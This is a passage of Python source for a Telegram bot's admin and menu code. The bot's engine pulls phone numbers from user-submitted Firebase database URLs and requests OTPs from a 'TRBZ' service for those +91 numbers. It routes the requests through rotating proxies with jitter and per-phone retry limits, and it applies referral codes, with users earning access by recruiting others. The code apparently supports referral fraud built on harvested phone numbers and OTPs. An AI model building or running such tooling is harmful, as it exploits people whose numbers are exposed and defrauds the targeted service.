        f"🌐 Proxies: <b>{PM.alive_count()}/{one('SELECT COUNT(*) c FROM proxies')['c']}</b> alive\n"
        f"📢 Channels: <b>{one('SELECT COUNT(*) c FROM channels')['c']}</b>\n"
        f"🛡 Admins: <b>{len(ADMIN_IDS) + one('SELECT COUNT(*) c FROM admins')['c']}</b>\n"
        f"📜 Job history: <b>{one('SELECT COUNT(*) c FROM job_history')['c']}</b>"
    )
    kb = K([[B("🟦 ◀️ Admin Home", "ad:home")]])
    if mid:
        edit_message(chat_id, mid, text, kb=kb)
    else:
        send_message(chat_id, text, kb=kb)

def admin_users_view(chat_id, uid, page=0, mid=None):
    per = 10
    total = one("SELECT COUNT(*) c FROM users")["c"]
    pages = max(1, (total + per - 1) // per)
    page = max(0, min(page, pages - 1))
    rows = q("SELECT * FROM users ORDER BY last_seen DESC LIMIT ? OFFSET ?",
             (per, page * per))
    lines = [f"👥 <b>Users</b> — page {page + 1}/{pages} · total {total}\n"]
    kbrows = []
    for r in rows:
        status = "🔓" if r["access_until"] > ts() else "🔒"
        banned = "🚫" if r["banned"] else ""
        lines.append(
            f"{status}{banned} <b>{E(r['first_name'] or 'User')}</b> "
            f"(@{E(r['username'] or '-')}) · <code>{r['id']}</code>\n"
            f"  ✅ {r['own_ref_success']} · 👥 {r['referrals']} · 💎 {E(r['trbz_ref'] or '—')}")
        kbrows.append([B(f"🟦 {r['first_name'] or 'User'} | {r['id']}", f"ad:u:{r['id']}")])
    nav = []
    if page > 0:
        nav.append(B("🟨 ◀️ Prev", f"ad:users:{page - 1}"))
    if page < pages - 1:
        nav.append(B("🟨 Next ▶️", f"ad:users:{page + 1}"))
    if nav:
        kbrows.append(nav)
    kbrows.append([B("🟨 🔎 Find User", "ad:find"), B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_user_detail(chat_id, uid, target, mid=None):
    u = user(target)
    if not u:
        send_message(chat_id, "❌ User not found.", kb=K([[B("🟦 ◀️ Users", "ad:users:0")]]))
        return
    req = max(1, get_int("req_refs", 3))
    fb_count = one("SELECT COUNT(*) c FROM firebases WHERE submitted_by=?", (target,))["c"]
    ref_by = user(u["referrer_id"]) if u["referrer_id"] else None
    ref_by_txt = f" (@{E(ref_by['username'] or '-')})" if ref_by else ""
    user_prox_alive = PM.alive_count(target) if PM else 0
    text = (
        f"👤 <b>USER DETAIL</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 ID: <code>{u['id']}</code>\n"
        f"📛 Name: <b>{E(u['first_name'] or '-')}</b>\n"
        f"🔗 Username: @{E(u['username'] or '-')}\n"
        f"📅 Joined: {fmt_dt(u['joined_at'])}\n"
        f"🕒 Last seen: {fmt_dt(u['last_seen'])}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Bot referrals: <b>{u['referrals']}/{req}</b> · lifetime: <b>{u['lifetime_referrals']}</b>\n"
        f"✅ Ref credited: {u['ref_credited']}\n"
        f"🧑‍🤝‍🧑 Referrer: {u['referrer_id'] or '-'}{ref_by_txt}\n"
        f"💎 Own TRBZ ref: <code>{E(u['trbz_ref'] or '—')}</code>\n"
        f"✅ Own ref successes: <b>{u['own_ref_success']}</b>\n"
        f"❌ Own ref fails: <b>{u['own_ref_fail']}</b>\n"
        f"🌐 Own proxies alive: <b>{user_prox_alive}</b>\n"
        f"🔐 Access until: {fmt_dt(u['access_until'])}\n"
        f"📡 Firebases: <b>{fb_count}</b>\n"
        f"✅ Verified join: {u['verified_join']}\n"
        f"🚫 Banned: {u['banned']}\n"
        f"🛡 Admin: {'yes' if is_admin(target) else 'no'}"
    )
    kbrows = [
        [B("🟩 ✅ Unban" if u["banned"] else "🟥 🚫 Ban",
           f"ad:unban:{target}" if u["banned"] else f"ad:ban:{target}"),
         B("🟨 💰 Add Hours", f"ad:credit:{target}")],
        [B("🟨 🔄 Reset Access/Refs", f"ad:reset:{target}"),
         B("🟥 🗑 Delete Firebases", f"ad:delfb:{target}")],
        [B("🟦 🔎 Find User", "ad:find"), B("🟦 ◀️ Users", "ad:users:0"),
         B("🟦 🏠 Admin", "ad:home")],
    ]
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_admins_view(chat_id, uid, mid=None):
    db_admins = q("SELECT * FROM admins ORDER BY added_at DESC")
    lines = ["🛡 <b>ADMINS</b>\n", "🔒 Environment admins (not removable):"]
    for a in ADMIN_IDS:
        u = user(a)
        lines.append(f"• <code>{a}</code> {E(u['first_name'] if u else '')}")
    lines.append("\n📝 DB admins:")
    kbrows = []
    if not db_admins:
        lines.append("• none")
    for a in db_admins:
        u = user(a["id"])
        lines.append(f"• <code>{a['id']}</code> {E(u['first_name'] if u else '')} · added {fmt_dt(a['added_at'])}")
        kbrows.append([B(f"🟥 🗑 Remove {a['id']}", f"ad:deladmin:{a['id']}")])
    kbrows.append([B("🟩 ➕ Add Admin", "ad:addadmin"), B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_channels_view(chat_id, uid, mid=None):
    chs = q("SELECT * FROM channels ORDER BY id")
    lines = ["📢 <b>FORCE-JOIN CHANNELS</b>\n"]
    kbrows = []
    if not chs:
        lines.append("• none configured")
    for c in chs:
        status = "⏸ paused" if c["paused"] else "🟢 active"
        lines.append(
            f"• <b>{E(c['title'] or c['chat_id'])}</b>\n"
            f"  id: <code>{E(c['chat_id'])}</code> · {status}\n"
            f"  link: {E(c['link'] or '-')}")
        kbrows.append([
            B("🟩 ▶️ Resume" if c["paused"] else "🟨 ⏸ Pause",
              f"ad:{'resume' if c['paused'] else 'pause'}:{c['id']}"),
            B(f"🟥 🗑 Delete #{c['id']}", f"ad:delch:{c['id']}"),
        ])
    kbrows.append([B("🟩 ➕ Add Channel", "ad:chadd"), B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_settings_view(chat_id, uid, mid=None):
    text = (
        f"⚙️ <b>BOT SETTINGS</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"💎 Global TRBZ ref (fallback): <code>{E(get_setting('trbz_ref', '') or '❌ not set')}</code>\n"
        f"👥 Required referrals: <b>{get_int('req_refs', 3)}</b>\n"
        f"⏱ Access hours: <b>{get_float('access_hours', 1.0)}h</b>\n"
        f"📨 OTP timeout: <b>{get_int('otp_timeout', 30)}s</b>\n"
        f"🧵 Workers: <b>{get_int('workers', 2)}</b>\n"
        f"📡 Max devices / firebase: <b>{get_int('max_per_fb', 100)}</b>\n"
        f"⏳ Jitter: <b>{get_float('jitter_min', 1.0)}s – {get_float('jitter_max', 2.0)}s</b>\n"
        f"🔁 Max attempts per phone: <b>{get_int('max_attempts', 3)}</b>\n"
        f"⏱ Start cooldown: <b>{get_int('start_cooldown', 10)}s</b>\n"
        f"🎯 Min proxies/user: <b>{get_int('min_proxies_user', 10)}</b>\n"
        f"🔌 Require proxy: {'🟩 ON' if get_int('require_proxy', 1) == 1 else '🟥 OFF'}\n"
        f"🛠 Maintenance: {'🟥 ON' if get_setting('maintenance', '0') == '1' else '🟩 OFF'}\n"
        f"📨 OTP debug: {'🟩 ON' if get_setting('otp_debug', '0') == '1' else '🟥 OFF'}\n"
        f"📞 Contact: {E(get_setting('owner_contact', '@brutaldeu'))}"
    )
    kb = K([
        [B("🟨 💎 Set Global TRBZ Ref", "ad:set:trbz_ref"),
         B("🟨 👥 Required Refs", "ad:set:req_refs")],
        [B("🟨 ⏱ Access Hours", "ad:set:access_hours"),
         B("🟨 📨 OTP Timeout", "ad:set:otp_timeout")],
        [B("🟨 🧵 Workers", "ad:set:workers"),
         B("🟨 📡 Max/FB", "ad:set:max_per_fb")],
        [B("🟨 ⏳ Jitter Min", "ad:set:jitter_min"),
         B("🟨 ⏳ Jitter Max", "ad:set:jitter_max")],
        [B("🟨 🔁 Max Attempts", "ad:set:max_attempts"),
         B("🟨 ⏱ Cooldown", "ad:set:start_cooldown")],
        [B("🟨 🎯 Min Proxies/User", "ad:set:min_proxies_user"),
         B("🟩 🔌 Toggle Require Proxy", "ad:tgl:require_proxy")],
        [B("🟥 🛠 Toggle Maintenance", "ad:tgl:maintenance"),
         B("🟦 📨 Toggle OTP Debug", "ad:tgl:otp_debug")],
        [B("🟨 📞 Set Contact", "ad:set:owner_contact"),
         B("🟦 🏠 Admin", "ad:home")],
    ])
    if mid:
        edit_message(chat_id, mid, text, kb=kb)
    else:
        send_message(chat_id, text, kb=kb)

def admin_fbs_view(chat_id, uid, page=0, mid=None):
    per = 10
    total = one("SELECT COUNT(*) c FROM firebases")["c"]
    pages = max(1, (total + per - 1) // per)
    page = max(0, min(page, pages - 1))
    rows = q("SELECT * FROM firebases ORDER BY id DESC LIMIT ? OFFSET ?",
             (per, page * per))
    lines = [f"📡 <b>FIREBASES</b> — page {page + 1}/{pages} · total {total}\n"]
    kbrows = []
    for r in rows:
        owner = user(r["submitted_by"])
        oname = f"{owner['first_name']} (@{owner['username'] or '-'})" if owner else "unknown"
        lines.append(
            f"#{r['id']} <code>{E(short(r['url'].rstrip('/'), 46))}</code>\n"
            f"   👤 {E(oname)} · <code>{r['submitted_by']}</code>\n"
            f"   ▶ {r['runs']} runs · ✅ {r['success']} success")
        kbrows.append([B(f"🟥 🗑 Delete #{r['id']}", f"ad:fbdel:{r['id']}")])
    nav = []
    if page > 0:
        nav.append(B("🟨 ◀️ Prev", f"ad:fbs:{page - 1}"))
    if page < pages - 1:
        nav.append(B("🟨 Next ▶️", f"ad:fbs:{page + 1}"))
    if nav:
        kbrows.append(nav)
    kbrows.append([B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_proxies_view(chat_id, uid, page=0, mid=None):
    per = 10
    total = one("SELECT COUNT(*) c FROM proxies")["c"]
    pages = max(1, (total + per - 1) // per)
    page = max(0, min(page, pages - 1))
    rows = q("SELECT * FROM proxies ORDER BY id DESC LIMIT ? OFFSET ?",
             (per, page * per))
    lines = [f"🌐 <b>PROXIES</b> — page {page + 1}/{pages} · total {total} · "
             f"alive {PM.alive_count()}\n"]
    kbrows = []
    for r in rows:
        lines.append(
            f"#{r['id']} {'🟢' if r['alive'] else '🔴'} "
            f"<code>{E(mask_proxy(short(r['url'], 55)))}</code>\n"
            f"   owner: <code>{r['owner_id']}</code> · fails {r['fails']}")
        kbrows.append([B(f"🟥 🗑 Delete #{r['id']}", f"ad:pdel:{r['id']}")])
    nav = []
    if page > 0:
        nav.append(B("🟨 ◀️ Prev", f"ad:proxies:{page - 1}"))
    if page < pages - 1:
        nav.append(B("🟨 Next ▶️", f"ad:proxies:{page + 1}"))
    if nav:
        kbrows.append(nav)
    kbrows.append([B("🟩 ➕ Add Proxy", "ad:padd"), B("🟨 🧪 Test All", "ad:ptest"),
                   B("🟥 🧹 Clear Dead", "ad:pclear")])
    kbrows.append([B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_logs_view(chat_id, uid, mid=None):
    rows = q("SELECT * FROM logs ORDER BY id DESC LIMIT 30")
    lines = ["📜 <b>LAST 30 LOGS</b>\n"]
    for r in reversed(rows):
        lines.append(f"<code>{fmt_dt(r['ts'])[-8:]}</code> [{r['level']}] {E(short(r['msg'], 110))}")
    kb = K([[B("🟨 🔄 Refresh", "ad:logs"), B("🟦 🏠 Admin", "ad:home")]])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=kb)
    else:
        send_message(chat_id, text, kb=kb)

def admin_phones_view(chat_id, uid, page=0, mid=None):
    per = 15
    total = one("SELECT COUNT(*) c FROM used_phones")["c"]
    pages = max(1, (total + per - 1) // per)
    page = max(0, min(page, pages - 1))
    rows = q("SELECT * FROM used_phones ORDER BY ts DESC LIMIT ? OFFSET ?",
             (per, page * per))
    lines = [f"📱 <b>USED PHONES</b> — page {page + 1}/{pages} · total {total}\n"]
    for r in rows:
        lines.append(
            f"• <code>+91{r['phone']}</code> — {r['status']} "
            f"(att {r['attempts']}) · u<code>{r['user_id']}</code>\n"
            f"  <i>{E(short(r['last_reason'] or '-', 60))}</i>")
    kbrows = [
        [B("🟥 Clear ALL", "ad:phones_clear_all"),
         B("🧹 Clear non-success", "ad:phones_clear_fail")],
        [B("♻️ Revive non-success", "ad:phones_revive")],
    ]
    nav = []
    if page > 0:
        nav.append(B("🟨 ◀️ Prev", f"ad:phones:{page - 1}"))
    if page < pages - 1:
        nav.append(B("🟨 Next ▶️", f"ad:phones:{page + 1}"))
    if nav:
        kbrows.append(nav)
    kbrows.append([B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_refs_view(chat_id, uid, page=0, mid=None):
    per = 15
    total = one("SELECT COUNT(*) c FROM referral_events")["c"]
    pages = max(1, (total + per - 1) // per)
    page = max(0, min(page, pages - 1))
    rows = q("SELECT * FROM referral_events ORDER BY id DESC LIMIT ? OFFSET ?",
             (per, page * per))
    lines = [f"👥 <b>REFERRAL EVENTS</b> — page {page + 1}/{pages} · total {total}\n"]
    for r in rows:
        nu = user(r["new_user"])
        rf = user(r["referrer"])
        lines.append(
            f"• <code>{fmt_dt(r['ts'])[-8:]}</code> "
            f"<b>{E(nu['first_name'] if nu else r['new_user'])}</b> → "
            f"<b>{E(rf['first_name'] if rf else r['referrer'])}</b>"
            f"{' · code=' + E(r['ref_code']) if r['ref_code'] else ''}")
    kbrows = []
    nav = []
    if page > 0:
        nav.append(B("🟨 ◀️ Prev", f"ad:refs:{page - 1}"))
    if page < pages - 1:
        nav.append(B("🟨 Next ▶️", f"ad:refs:{page + 1}"))
    if nav:
        kbrows.append(nav)
    kbrows.append([B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def admin_jobs_view(chat_id, uid, mid=None):
    with JOBS_LOCK:
        items = list(JOBS.items())
    lines = ["⚡ <b>LIVE JOBS</b>\n"]
    kbrows = []
    if not items:
        lines.append("• no running jobs")
    for j_uid, j in items:
        st = j["state"]
        elapsed = int(time.time() - st.get("start", time.time()))
        lines.append(
            f"• <code>{j_uid}</code> — {'running' if st.get('running') else 'stopped'} "
            f"· {st.get('done', 0)}/{st.get('total', 0)} "
            f"· ✅{st.get('success', 0)} ❌{st.get('failed', 0)} "
            f"· {elapsed}s")
        kbrows.append([B(f"🟥 🛑 Stop {j_uid}", f"ad:jobstop:{j_uid}")])
    kbrows.append([B("🟨 🔄 Refresh", "ad:jobs"), B("🟦 🏠 Admin", "ad:home")])
    text = "\n".join(lines)
    if mid:
        edit_message(chat_id, mid, text, kb=K(kbrows))
    else:
        send_message(chat_id, text, kb=K(kbrows))

def build_diag():
    lines = ["🩺 <b>DIAGNOSTICS</b>\n"]
    me = tg("getMe")
    bot_id = me.get("id") if me else None
    bot_name = me.get("username") if me else "?"
    lines.append(f"🤖 Bot: @{bot_name} · id <code>{bot_id}</code>")
    ref = get_setting("trbz_ref", "")
    lines.append(f"💎 Global TRBZ ref: {'✅ ' + E(ref) if ref else '❌ NOT SET (users set own)'}")
    lines.append(f"👥 Required refs: {get_int('req_refs', 3)} · "
                 f"hours {get_float('access_hours', 1.0)}")
    lines.append(f"🌐 Proxies: alive {PM.alive_count()} / "
                 f"{one('SELECT COUNT(*) c FROM proxies')['c']} · "
                 f"min/user {get_int('min_proxies_user', 10)}")
    chs = q("SELECT * FROM channels")
    if chs:
        lines.append("📢 Channels:")
        for c in chs:
            if c["paused"]:
                lines.append(f"  • {E(c['title'])} — ⏸ paused")
                continue
            status = "?"
            if bot_id:
                res = tg("getChatMember", chat_id=c["chat_id"], user_id=bot_id)
                status = res.get("status") if res else "error"
            ok = status in ("administrator", "creator")
            lines.append(f"  • {E(c['title'])} — {'✅' if ok else '⚠️'} bot:{status}")
    else:
        lines.append("📢 Channels: none")
    try:
        r = requests.post(API_BASE + "/auth/request-otp/",
                          json={"countryCode": "+91", "mobileNumber": "9000000000"},
                          headers=API_HDR, timeout=8, verify=False)
        lines.append(f"🌐 TRBZ API: reachable (HTTP {r.status_code})")
    except Exception as e:
        lines.append(f"🌐 TRBZ API: ❌ {str(e)[:80]}")
    lines.append(f"📡 Firebases: {one('SELECT COUNT(*) c FROM firebases')['c']} · "
                 f"used phones: {one('SELECT COUNT(*) c FROM used_phones')['c']}")
    lines.append(f"👥 Users: {one('SELECT COUNT(*) c FROM users')['c']} · "
                 f"referral events: {one('SELECT COUNT(*) c FROM referral_events')['c']}")
    lines.append(f"📜 Logs: {one('SELECT COUNT(*) c FROM logs')['c']} · "
                 f"job history: {one('SELECT COUNT(*) c FROM job_history')['c']}")
    return "\n".join(lines)

def do_export(chat_id):
    data = {
        "exported_at": datetime.now().isoformat(),
        "users": [dict(r) for r in q("SELECT * FROM users")],
        "admins": [dict(r) for r in q("SELECT * FROM admins")],
        "channels": [dict(r) for r in q("SELECT * FROM channels")],
        "firebases": [dict(r) for r in q("SELECT * FROM firebases")],
        "proxies": [dict(r) for r in q("SELECT * FROM proxies")],
        "settings": [dict(r) for r in q("SELECT * FROM settings")],
        "referral_events": [dict(r) for r in q("SELECT * FROM referral_events")],
        "job_history": [dict(r) for r in q("SELECT * FROM job_history ORDER BY id DESC LIMIT 500")],
        "logs": [dict(r) for r in q("SELECT * FROM logs ORDER BY id DESC LIMIT 1000")],
    }
    raw = json.dumps(data, indent=2, default=str).encode()
    ok = tg_doc(chat_id, f"trbz_export_{int(time.time())}.json", raw, "📤 Bot export")
    if not ok:
        send_message(chat_id, "❌ Export failed.")

def do_broadcast(chat_id, text):
    users = q("SELECT id FROM users WHERE banned=0")
    okc = failc = 0
    for r in users:
        res = send_message(r["id"], text)
        if res:
            okc += 1
        else:
            failc += 1
        time.sleep(0.05)
    send_message(chat_id, f"📣 <b>Broadcast done</b>\n✅ {okc} · ❌ {failc}",
                 kb=K([[B("🟦 🏠 Admin", "ad:home")]]))

def test_firebase_async(chat_id, url):
    def run():
        ev = threading.Event()
        u = norm_fb(url)
        if not u:
            send_message(chat_id, "❌ Invalid Firebase URL.")
            return
        devs = extract_devices(u, ev)
        if devs:
            send_message(chat_id,
                         f"🧪 <b>Firebase Test</b>\n"
                         f"🔗 <code>{E(short(u.rstrip('/'), 50))}</code>\n"
                         f"📱 Devices with phones: <b>{len(devs)}</b>\n"
                         f"👤 Sample: {E(', '.join('+91' + d['phone'] for d in devs[:5]))}",
                         kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
        else:
            send_message(chat_id,
                         f"🧪 <b>Firebase Test</b>\n"
                         f"🔗 <code>{E(short(u.rstrip('/'), 50))}</code>\n"
                         f"⚠️ No devices / no phones found (or DB not readable).",
                         kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
    threading.Thread(target=run, daemon=True).start()

# ───────────────────────────── PROMPTS ─────────────────────────────
def ask(chat_id, uid, key, text):
    with STATE_LOCK:
        STATE[uid] = {"type": "prompt", "key": key}
    send_message(chat_id, text, kb=K([[B("🟥 ❌ Cancel", "m:cancel")]]))

def handle_prompt(uid, chat_id, text):
    with STATE_LOCK:
        st = STATE.pop(uid, None)
    if not st:
        return
    key = st["key"]
    if key == "add_fb":
        handle_add_fb(uid, chat_id, text)
        return
    if key == "add_proxy":
        handle_add_proxy(uid, chat_id, text)
        return
    if key == "refcode":
        code = re.sub(r"[^A-Za-z0-9_-]", "", text.strip()).upper()[:32]
        if not code:
            send_message(chat_id, "❌ Invalid code.", kb=user_menu_kb(uid))
            return
        x("UPDATE users SET trbz_ref=? WHERE id=?", (code, uid))
        log("info", f"user set own ref {code}", uid)
        send_message(chat_id,
                     f"✅ <b>Your TRBZ referral code saved:</b>\n<code>{E(code)}</code>\n\n"
                     f"The engine will use this code for your referrals.",
                     kb=K([[B("🟩 🚀 Start Engine", "m:start")],
                           [B("🟦 🏠 Main Menu", "m:menu")]]))
        return

    if not is_admin(uid):
        send_message(chat_id, "❌ Not allowed.")
        return

    if key == "addadmin":
        try:
            tid = int(re.sub(r"\D", "", text))
        except Exception:
            send_message(chat_id, "❌ Invalid id.")
            return
        if not user(tid):
            send_message(chat_id, "⚠️ User must have started the bot first. Added anyway.")
        x("INSERT OR IGNORE INTO admins(id, added_by, added_at) VALUES(?,?,?)",
          (tid, uid, ts()))
        admin_admins_view(chat_id, uid)
        return

    if key.startswith("set:"):
        k = key.split(":", 1)[1]
        val = text.strip()
        try:
            if k == "trbz_ref":
                val = re.sub(r"[^A-Za-z0-9_-]", "", val.upper())[:32]
                if not val:
                    raise ValueError("empty")
            elif k in ("req_refs", "otp_timeout", "workers", "max_per_fb",
                       "max_attempts", "start_cooldown", "min_proxies_user"):
                val = str(int(val))
                iv = int(val)
                if k == "req_refs" and not (1 <= iv <= 100):
                    raise ValueError("range")
                if k == "otp_timeout" and not (5 <= iv <= 180):
                    raise ValueError("range")
                if k == "workers" and not (1 <= iv <= 8):
                    raise ValueError("range")
                if k == "max_per_fb" and not (1 <= iv <= 500):
                    raise ValueError("range")
                if k == "max_attempts" and not (1 <= iv <= 10):
                    raise ValueError("range")
                if k == "start_cooldown" and not (0 <= iv <= 600):
                    raise ValueError("range")
                if k == "min_proxies_user" and not (0 <= iv <= 100):
                    raise ValueError("range")
            elif k in ("access_hours", "jitter_min", "jitter_max"):
                fv = float(val)
                if fv < 0 or fv > 24:
                    raise ValueError("range")
                val = str(fv)
            elif k == "owner_contact":
                if not val:
                    raise ValueError("empty")
            set_setting(k, val)
            log("info", f"setting {k}={val}", uid)
        except Exception:
            send_message(chat_id, "❌ Invalid value. Try again via Settings.",
                         kb=K([[B("🟨 ⚙️ Settings", "ad:settings")]]))
            return
        admin_settings_view(chat_id, uid)
        return

    if key.startswith("credit:"):
        tid = int(key.split(":", 1)[1])
        try:
            hours = float(text.strip())
            if hours <= 0 or hours > 1000:
                raise ValueError
        except Exception:
            send_message(chat_id, "❌ Invalid hours.")
            return
        u = user(tid)
        if not u:
            send_message(chat_id, "❌ User not found.")
            return
        secs = int(hours * 3600)
        base = max(ts(), u["access_until"])
        x("UPDATE users SET access_until=? WHERE id=?", (base + secs, tid))
        admin_user_detail(chat_id, uid, tid)
        try:
            send_message(tid, f"🎁 <b>Admin granted you {hours}h access!</b>\n"
                              f"🔓 Until: <b>{fmt_dt(base + secs)}</b>",
                         kb=user_menu_kb(tid))
        except Exception:
            pass
        return

    if key == "chadd":
        parts = [p.strip() for p in text.split("|")]
        if not parts or not parts[0]:
            send_message(chat_id, "❌ Format: chat_id | title | link")
            return
        chat_id_ch = parts[0]
        title = parts[1] if len(parts) > 1 else ""
        link = parts[2] if len(parts) > 2 else ""
        if not title:
            res = tg("getChat", chat_id=chat_id_ch)
            title = res.get("title") if res else chat_id_ch
        if not link and chat_id_ch.startswith("@"):
            link = f"https://t.me/{chat_id_ch[1:]}"
        x("INSERT OR REPLACE INTO channels(chat_id, title, link, paused, added_by, added_at) "
          "VALUES(?,?,?,0,?,?)", (chat_id_ch, title, link, uid, ts()))
        log("info", f"channel added {chat_id_ch}", uid)
        with CH_CHECK_LOCK:
            CH_CHECK_CACHE.clear()
        admin_channels_view(chat_id, uid)
        return

    if key == "bcast":
        do_broadcast(chat_id, text)
        return

    if key == "find":
        s = text.strip().lstrip("@")
        rows = []
        if s.isdigit():
            r = user(int(s))
            if r:
                rows = [r]
        else:
            rows = [dict(r) for r in q(
                "SELECT * FROM users WHERE LOWER(username) LIKE ? LIMIT 10",
                ("%" + s.lower() + "%",))]
        if not rows:
            send_message(chat_id, "❌ No users found.", kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
            return
        kbrows = []
        lines = ["🔎 <b>Search results</b>\n"]
        for r in rows:
            lines.append(f"• <b>{E(r['first_name'] or 'User')}</b> "
                         f"@{E(r['username'] or '-')} · <code>{r['id']}</code>")
            kbrows.append([B(f"🟦 👤 {r['id']}", f"ad:u:{r['id']}")])
        kbrows.append([B("🟦 🏠 Admin", "ad:home")])
        send_message(chat_id, "\n".join(lines), kb=K(kbrows))
        return

    if key == "testfb":
        test_firebase_async(chat_id, text.strip())
        return

    if key == "addproxy_admin":
        handle_add_proxy(uid, chat_id, text)
        return

# ───────────────────────────── CALLBACK ROUTING ─────────────────────────────
def on_cb(cq):
    cqid = cq["id"]
    uid = cq["from"]["id"]
    data = cq.get("data", "")
    msg = cq.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id")
    mid = msg.get("message_id")
    answer_cb(cqid)
    try:
        u = ensure_user(cq["from"])
    except Exception as e:
        log("err", f"ensure_user: {e}")
        return
    if u["banned"]:
        send_message(chat_id, f"🚫 You are banned. Contact "
                              f"{E(get_setting('owner_contact', '@brutaldeu'))}.")
        return
    try:
        route_cb(uid, chat_id, mid, data, cq)
    except Exception as e:
        log("err", f"cb {data}: {e}\n{traceback.format_exc()[:350]}", uid)
        send_message(chat_id, "⚠️ Internal error. Check admin logs.")

def route_cb(uid, chat_id, mid, data, cq):
    if data.startswith("ad:"):
        if not is_admin(uid):
            send_message(chat_id, "❌ Admin only.")
            return
        admin_route(uid, chat_id, mid, data)
        return

    if data == "m:noop":
        return
    if data == "m:menu":
        send_main(chat_id, uid, edit_mid=mid)
        return
    if data == "m:cancel":
        with STATE_LOCK:
            STATE.pop(uid, None)
        send_main(chat_id, uid, edit_mid=mid)
        return
    if data == "m:check":
        with CH_CHECK_LOCK:
            CH_CHECK_CACHE.pop(uid, None)
        missing = missing_channels(uid)
        if missing:
            send_message(chat_id, "❌ You haven't joined all channels yet. Join and press again.")
            send_join_ui(chat_id, uid, missing)
            return
        u = user(uid)
        if u and not u["verified_join"]:
            x("UPDATE users SET verified_join=1 WHERE id=?", (uid,))
        maybe_credit(uid)
        send_main(chat_id, uid, edit_mid=mid)
        return
    if data == "m:refcode":
        u = user(uid)
        cur = u["trbz_ref"] if u else ""
        text = (
            f"💎 <b>YOUR TRBZ REFERRAL CODE</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Current code: <code>{E(cur or '—')}</code>\n"
            f"✅ Ref successes with your code: <b>{u['own_ref_success'] if u else 0}</b>\n"
            f"❌ Ref fails: <b>{u['own_ref_fail'] if u else 0}</b>\n\n"
            f"Your own code is used when the engine applies referrals."
        )
        kb = K([
            [B("🟨 ✏️ Set / Change Code", "m:refcode_set")],
            [B("🟥 🗑 Remove Code", "m:refcode_del")],
            [B("🟦 🏠 Main Menu", "m:menu")],
        ])
        if mid:
            edit_message(chat_id, mid, text, kb=kb)
        else:
            send_message(chat_id, text, kb=kb)
        return
    if data == "m:refcode_set":
        ask(chat_id, uid, "refcode",
            "💎 <b>Send your TRBZ referral code</b>\n"
            "Example: <code>ABC123</code>")
        return
    if data == "m:refcode_del":
        x("UPDATE users SET trbz_ref='' WHERE id=?", (uid,))
        send_message(chat_id, "✅ Your referral code removed. Engine will fall back to global code.",
                     kb=user_menu_kb(uid))
        return
    if data == "m:add":
        if not require_access(chat_id, uid):
            return
        ask(chat_id, uid, "add_fb",
            "📡 <b>Send Firebase URLs</b>\n\n"
            "Send one per line (or many, line by line).\n"
            "Example:\n<code>https://xxx-default-rtdb.firebaseio.com</code>")
        return
    if data == "m:list":
        show_fb_list(chat_id, uid, mid=mid)
        return
    if data == "m:clear":
        send_message(chat_id, "🗑 <b>Clear all your firebases?</b>",
                     kb=K([[B("🟥 ✅ Yes, clear all", "m:clear2"),
                            B("🟦 ❌ Cancel", "m:menu")]]))
        return
    if data == "m:clear2":
        x("DELETE FROM firebases WHERE submitted_by=?", (uid,))
        send_message(chat_id, "✅ All your firebases removed.", kb=user_menu_kb(uid))
        return
    if data == "m:start":
        start_engine(uid, chat_id)
        return
    if data == "m:stop":
        stop_engine(uid, chat_id)
        return
    if data == "m:status":
        with JOBS_LOCK:
            j = JOBS.get(uid)
        if j and j["state"].get("running"):
            send_message(chat_id, render_progress(j["state"]),
                         kb=K([[B("🟥 🛑 Stop Engine", "m:stop")]]))
        elif uid in LAST_RESULT:
            send_message(chat_id, render_progress(LAST_RESULT[uid], final=True),
                         kb=user_menu_kb(uid))
        else:
            send_message(chat_id, "⚪ Engine idle — no job yet.", kb=user_menu_kb(uid))
        return
    if data == "m:refer":
        u = user(uid)
        req = max(1, get_int("req_refs", 3))
        hours = get_float("access_hours", 1.0)
        link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
        share = ("https://t.me/share/url?url=" + quote(link) +
                 "&text=" + quote("Join this bot and earn unlimited TRBZ access!"))
        prog = u["referrals"]
        bar = "▰" * min(prog, req) + "▱" * max(0, req - prog)
        text = (
            f"👥 <b>REFER & EARN</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🔗 Your link:\n<code>{E(link)}</code>\n\n"
            f"🎯 Need <b>{req}</b> referrals → <b>{hours}h</b> unlimited access\n"
            f"📊 Progress: <b>{prog}/{req}</b>  {bar}\n"
            f"🏆 Lifetime referrals: <b>{u['lifetime_referrals']}</b>\n"
            f"✅ TRBZ refs counted: <b>{u['own_ref_success']}</b>\n"
